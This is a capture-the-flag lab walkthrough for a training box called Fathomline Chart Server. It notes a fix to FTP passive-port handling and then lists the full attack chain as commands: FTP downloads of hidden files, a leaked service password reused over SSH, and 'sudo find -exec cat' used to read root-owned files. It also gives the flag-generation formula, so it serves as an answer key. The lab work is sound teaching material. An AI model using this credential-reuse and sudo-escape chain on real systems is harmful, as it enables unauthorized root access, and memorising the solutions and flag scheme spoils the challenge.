# Fathomline — Chart Server: live-platform walkthrough

Verified end to end through a real orchestrator-provisioned instance
(Docker backend), not just a standalone `docker run`. All 10 genuine
flags obtained via real FTP/SSH exploitation, cross-checked against
`HMAC-SHA256(team_secret, f"{box_id}:{n}")[:10]` wrapped in `HLC{...}`
— the same formula `ctf-platform/app/flags.py:expected_flag()` uses,
so these values are exactly what a live submission must match.

## Found and fixed (2026-12-17)

**PASV data connections never worked when provisioned live.**
`ctf-orchestrator` allocates a real per-instance host port range (e.g.
20004-20014) and passes it into the container via `PASV_MIN_PORT`/
`PASV_MAX_PORT` env vars (container_port == host_port by design — no
NAT translation for FTP passive mode), but `docker/entrypoint.sh` only
ever consumed `PASV_ADDRESS` from the env; the static `pasv_min_port=
21100`/`pasv_max_port=21110` baked into `docker/vsftpd.conf` was never
overridden. Every passive-mode listing/download (flags 1-5, everything
served over FTP) failed with the client unable to reach the port
vsftpd announced, since that port was never actually published by the
orchestrator. Fixed by adding two `sed` overrides in `entrypoint.sh`
for `PASV_MIN_PORT`/`PASV_MAX_PORT`, same shape as the existing
`PASV_ADDRESS` handling, before vsftpd starts.

## Full verified chain (test secret, fresh instance via POST /instances)

```
curl --ftp-pasv ftp://<host>:<ftp_port>/charts/welcome.txt         # Flag 1
curl --ftp-pasv ftp://<host>:<ftp_port>/charts/vessel_roster.txt   # Flag 2
curl --ftp-pasv ftp://<host>:<ftp_port>/archive/readme.txt         # Flag 3 (archive/ unlisted but reachable by name)
curl --ftp-pasv ftp://<host>:<ftp_port>/archive/backup_svc_charts.cfg.bak   # Flag 4 + leaked svc_charts password
curl --ftp-pasv -u svc_charts:'Fathom2024!' ftp://<host>:<ftp_port>/engineering_memo.txt   # Flag 5

ssh svc_charts@<host> -p <ssh_port>      # password: Fathom2024! (same leaked credential, reused)
cat user.txt                              # Flag 6
cat notes.txt                             # Flag 7 + hint toward passwordless sudo on `find`
sudo find /var/log/bridge_ops.log -exec cat {} \;        # Flag 8 (GTFOBins root-read escape)
sudo find /root/decommission_notes.txt -exec cat {} \;   # Flag 9
sudo find /root/root.txt -exec cat {} \;                 # Flag 10
```

All 10 values were cross-checked directly against
`hmac.new(team_secret, f"fathomline-noob-chartserver:{n}", sha256).hexdigest()[:10]`
for n=1..10 and matched exactly.
